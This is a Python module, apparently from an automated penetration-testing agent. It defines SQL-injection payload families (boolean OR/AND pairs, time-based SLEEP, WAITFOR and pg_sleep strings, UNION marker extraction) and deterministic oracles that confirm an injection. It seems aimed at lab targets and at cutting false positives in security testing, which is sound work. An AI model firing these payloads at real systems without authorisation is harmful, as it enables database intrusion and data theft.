"""SQL-injection probe families + a DETERMINISTIC differential oracle.

Why this exists: the agent sent zero SQL-injection payloads, so a database-backed hole (e.g. DVLA's T4) was
an automatic miss — you cannot capture what you never attempt. This adds the capability.

Confirmation philosophy (keeps zero false positives): a SQLi finding is confirmed ONLY by observable,
deterministic evidence —
  * a consistent **boolean** differential (a TRUE condition and a FALSE condition reliably produce different
    responses),
  * a reliable **time** delay (a sleep payload reliably delays the reply), or
  * an actual **extraction** (an attacker-chosen marker comes back in the reply).
A database **error string alone** ("SQL syntax error", "sqlite", ...) is a *lead*, never a confirmation — so
error-based signal does NOT pass the oracle. The oracle produces a verdict with `confirmed=True` only in the
cases above, so it plugs straight into `judge.is_confirmed_finding` (success AND confirmed) without weakening
the one-line zero-FP invariant.

The engine is pure: the caller injects `send` / `send_timed` (how to reach the target), so it is fully
unit-testable offline. Live wiring (reaching a real endpoint) belongs in the execution/MCP layer.
"""
from __future__ import annotations

from dataclasses import dataclass

# --- payload families (generic, target-agnostic) --------------------------------------------------------

# (true_condition, false_condition) appended after a value, closing a quoted string or a bare numeric context.
BOOLEAN_PAIRS: list[tuple[str, str]] = [
    ("' OR '1'='1", "' OR '1'='2"),
    ("' AND '1'='1", "' AND '1'='2"),
    ('" OR "1"="1', '" OR "1"="2'),
    (" OR 1=1-- ", " OR 1=2-- "),
    (") OR ('1'='1", ") OR ('1'='2"),
]

# (payload, expected_delay_seconds) across the common dialects (MySQL / MSSQL / Postgres).
TIME_PAYLOADS: list[tuple[str, int]] = [
    ("' OR SLEEP(3)-- ", 3),
    ("'; WAITFOR DELAY '0:0:3'-- ", 3),
    ("' OR pg_sleep(3)-- ", 3),
    ("' AND SLEEP(3)-- ", 3),
]

# UNION extraction: a recognisable marker is placed in the projected column; if it echoes back, we extracted.
UNION_PAYLOADS: list[str] = [
    "' UNION SELECT '{marker}'-- ",
    "' UNION SELECT '{marker}',NULL-- ",
    "' UNION SELECT NULL,'{marker}'-- ",
]

# Strings that mean "a DB error leaked" — a LEAD only, deliberately never enough to confirm on their own.
_ERROR_ONLY_SIGNS = (
    "sql syntax", "you have an error in your sql", "unclosed quotation", "quoted string not properly",
    "sqlite", "psql:", "odbc", "sqlstate", "ora-0", "mysql_fetch", "pg_query", "syntax error at or near",
)

# Phrases that mean the app DECLINED (a refusal), or returned NO DATA. Used to reject a fake "differential"
# between two refusals: an LLM-fronted target varies its wording, so two refusals "differ" textually without
# any SQL behaviour behind it. Neither a refusal nor a no-data reply is a positive data signal.
_REFUSAL_SIGNS = (
    "can't", "cannot", "can not", "won't", "will not", "i won't", "not able", "unable",
    "i'm sorry", "i am sorry", "sorry", "not allowed", "not permitted", "refuse", "decline",
    "not a valid", "isn't a valid", "is not a valid", "that's not", "thats not", "injection",
)
_NODATA_SIGNS = (
    "no record", "no records", "not found", "no results", "no result", "no match", "no matches",
    "nothing found", "0 rows", "no rows", "no data", "couldn't find", "could not find",
    "no such", "doesn't exist", "does not exist",
)

_DEFAULT_MARKER = "s7qMrk42zz"


@dataclass
class SqliResult:
    """A deterministic SQLi verdict. `confirmed` is True ONLY on a real differential/extraction.

    Shaped so `judge.is_confirmed_finding` (success AND confirmed) accepts it unchanged.
    """
    confirmed: bool = False
    success: bool = False
    method: str = ""            # 'boolean' | 'time' | 'union' | ''
    evidence: str = ""
    error_signal: bool = False  # a DB error string was seen — a suspected lead, not a confirmation


def _norm(text: str | None) -> str:
    return " ".join((text or "").split()).lower()


def has_error_signal(text: str | None) -> bool:
    """True if the reply leaks a DB error. On its own this is a lead, not a confirmation."""
    low = _norm(text)
    return any(s in low for s in _ERROR_ONLY_SIGNS)


def _looks_like_refusal(text: str | None) -> bool:
    """True if the reply is a decline / block rather than data."""
    low = _norm(text)
    return any(s in low for s in _REFUSAL_SIGNS)


def _looks_like_no_data(text: str | None) -> bool:
    """True if the reply explicitly says it found nothing."""
    low = _norm(text)
    return any(s in low for s in _NODATA_SIGNS)


def _is_data_bearing(text: str | None) -> bool:
    """A positive, data-like reply: non-empty and NOT a refusal / DB error / no-data response."""
    return bool(text) and not _looks_like_refusal(text) and not has_error_signal(text) \
        and not _looks_like_no_data(text)


def _is_absent(reply: str, data_reply: str) -> bool:
    """The 'no-data' side of a differential: empty, a refusal/error/no-data reply, or clearly shorter than
    the data-bearing side (rows returned vs none)."""
    return (not reply) or _looks_like_refusal(reply) or has_error_signal(reply) \
        or _looks_like_no_data(reply) or (len(reply) < 0.5 * len(data_reply))


def boolean_oracle(send, baseline: str = "", pairs=BOOLEAN_PAIRS, repeats: int = 2) -> SqliResult:
    """`send(payload) -> reply_text`. Confirmed ONLY by a genuine, data-bearing boolean differential.

    A real injection makes a TRUE condition return data (rows) while the FALSE condition returns none. We
    therefore require, for a pair, that ACROSS repeats:
      * the TRUE reply is STABLE (identical across calls) and DATA-BEARING (not a refusal / DB error / no-data);
      * the FALSE reply is STABLE and ABSENT (empty, a refusal/error/no-data reply, or clearly shorter);
      * the two differ.

    This rejects the LLM-fronted failure mode that produced a false positive: a chat model refuses both
    conditions and merely WORDS the two refusals differently. Two refusals are not a SQL differential, and a
    model that varies its wording every call is not stable — so neither confirms. When unsure, do NOT confirm
    (zero-FP first). `is_confirmed_finding` still gates on success AND confirmed.
    """
    reps = max(2, repeats)  # >=2 so stability is checkable; nondeterministic (e.g. LLM) replies fail it
    for tcond, fcond in pairs:
        tset = {_norm(send(baseline + tcond)) for _ in range(reps)}
        fset = {_norm(send(baseline + fcond)) for _ in range(reps)}
        if len(tset) != 1 or len(fset) != 1:          # not stable -> a varying (chatbot) reply, not a DB
            continue
        t = next(iter(tset))
        f = next(iter(fset))
        if t == f or not _is_data_bearing(t) or not _is_absent(f, t):
            continue
        return SqliResult(True, True, "boolean",
                          f"boolean differential: TRUE {tcond!r} returned data, FALSE {fcond!r} did not, "
                          f"stable across {reps} repeats")
    return SqliResult()


def time_oracle(send_timed, baseline: str = "", payloads=TIME_PAYLOADS, margin: float = 0.6,
                repeats: int = 2) -> SqliResult:
    """`send_timed(payload) -> elapsed_seconds`. Confirmed when a sleep payload reliably adds ~delay."""
    base = min(send_timed(baseline) for _ in range(max(1, repeats)))
    for payload, delay in payloads:
        hits = [send_timed(baseline + payload) for _ in range(max(1, repeats))]
        if all(h >= base + delay * margin for h in hits):
            return SqliResult(True, True, "time",
                              f"time differential: {payload!r} reliably delayed the reply by ~{delay}s")
    return SqliResult()


def union_oracle(send, baseline: str = "", marker: str = _DEFAULT_MARKER, payloads=UNION_PAYLOADS) -> SqliResult:
    """`send(payload) -> reply_text`. Confirmed when the attacker-chosen marker is extracted into the reply."""
    for p in payloads:
        out = send(baseline + p.format(marker=marker))
        if marker in (out or ""):
            return SqliResult(True, True, "union",
                              f"extraction: attacker-chosen marker {marker!r} echoed back in the reply")
    return SqliResult()


def probe_sqli(send=None, send_timed=None, baseline: str = "", *, marker: str = _DEFAULT_MARKER) -> SqliResult:
    """Minimal direct probe: try boolean -> union -> time, return the first CONFIRMED result.

    If none confirms but an error string leaked, return an unconfirmed result flagged `error_signal` (a
    suspected lead the agent may escalate). `send(payload)->text`; `send_timed(payload)->seconds` (optional).
    """
    if send is not None:
        r = boolean_oracle(send, baseline)
        if r.confirmed:
            return r
        r = union_oracle(send, baseline, marker=marker)
        if r.confirmed:
            return r
    if send_timed is not None:
        r = time_oracle(send_timed, baseline)
        if r.confirmed:
            return r
    # nothing confirmed — surface an error-string lead if one showed up (never counts as a finding)
    if send is not None and has_error_signal(send(baseline + "'")):
        return SqliResult(False, False, "", "DB error string only — suspected lead, not confirmed",
                          error_signal=True)
    return SqliResult()
